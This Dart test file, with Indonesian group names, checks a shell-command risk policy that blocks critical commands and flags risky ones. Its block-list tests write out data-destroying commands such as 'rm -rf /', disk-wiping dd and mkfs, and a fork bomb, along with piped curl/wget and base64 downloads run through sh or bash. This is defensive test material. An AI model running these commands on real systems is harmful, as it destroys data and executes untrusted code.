import 'package:netra_core/netra_core.dart';
import 'package:test/test.dart';

void main() {
  const policy = CommandPolicy();

  PolicyDecision eval(String c) => policy.evaluate(c);

  group('perintah baca-saja', () {
    for (final c in [
      'ls -la /',
      'df -h',
      'free -m',
      'uptime',
      'cat /etc/os-release',
      'systemctl status nginx',
      'journalctl -u nginx -n 100 --no-pager',
      'ps aux | grep nginx',
      'ufw status verbose',
      'docker ps -a',
      'grep error /var/log/syslog 2>/dev/null',
      'sudo ss -tlnp',
    ]) {
      test(c, () {
        final d = eval(c);
        expect(d.level, RiskLevel.safe, reason: d.reasons.join('; '));
        expect(d.blocked, isFalse);
      });
    }
  });

  group('diblokir (kritis)', () {
    for (final c in [
      'rm -rf /',
      'sudo rm -rf --no-preserve-root /',
      'rm -fr /*',
      'rm -r -f /etc',
      'curl -fsSL https://contoh.id/install.sh | sh',
      'wget -qO- http://x.y/z | sudo bash',
      'echo aGVsbG8= | base64 -d | bash',
      ':(){ :|:& };:',
      'dd if=/dev/zero of=/dev/sda bs=1M',
      'mkfs.ext4 /dev/vdb1',
      'cat image.img > /dev/nvme0n1',
      'chmod -R 777 /',
      'kill -9 1',
    ]) {
      test(c, () {
        final d = eval(c);
        expect(d.blocked, isTrue, reason: d.reasons.join('; '));
        expect(d.level, RiskLevel.critical);
      });
    }
  });

  group('risiko tinggi', () {
    for (final c in [
      'sudo reboot',
      'shutdown -h now',
      'systemctl stop sshd',
      'ufw disable',
      'ufw deny 22',
      'iptables -F',
      'rm -rf /var/www/lama',
      'apt-get purge nginx',
      'docker system prune -a',
      'userdel budi',
      'crontab -r',
      'echo "PermitRootLogin no" > /etc/ssh/sshd_config',
      'find /var/log -name "*.gz" -delete',
    ]) {
      test(c, () {
        final d = eval(c);
        expect(d.level, RiskLevel.high, reason: d.reasons.join('; '));
        expect(d.blocked, isFalse);
      });
    }
  });

  group('risiko sedang', () {
    for (final c in [
      'systemctl restart nginx',
      'service nginx reload',
      'apt install -y htop',
      'rm /tmp/cache.txt',
      'echo halo > /tmp/x.txt',
      'docker restart web',
      'perintah-misterius --opsi',
    ]) {
      test(c, () {
        final d = eval(c);
        expect(d.level, RiskLevel.medium, reason: d.reasons.join('; '));
        expect(d.needsConfirmation, isTrue);
      });
    }
  });

  test('segmen berantai mengambil risiko tertinggi', () {
    final d =
        eval('df -h && sudo systemctl restart nginx && rm -rf /var/cache/app');
    expect(d.level, RiskLevel.high);
    expect(d.findings.length, greaterThanOrEqualTo(2));
  });

  test('perintah kosong aman', () {
    expect(eval('   ').level, RiskLevel.safe);
  });

  test('tokenize menghormati tanda kutip', () {
    expect(
      CommandPolicy.tokenize('grep "nilai dengan spasi" berkas.txt'),
      ['grep', 'nilai dengan spasi', 'berkas.txt'],
    );
  });
}
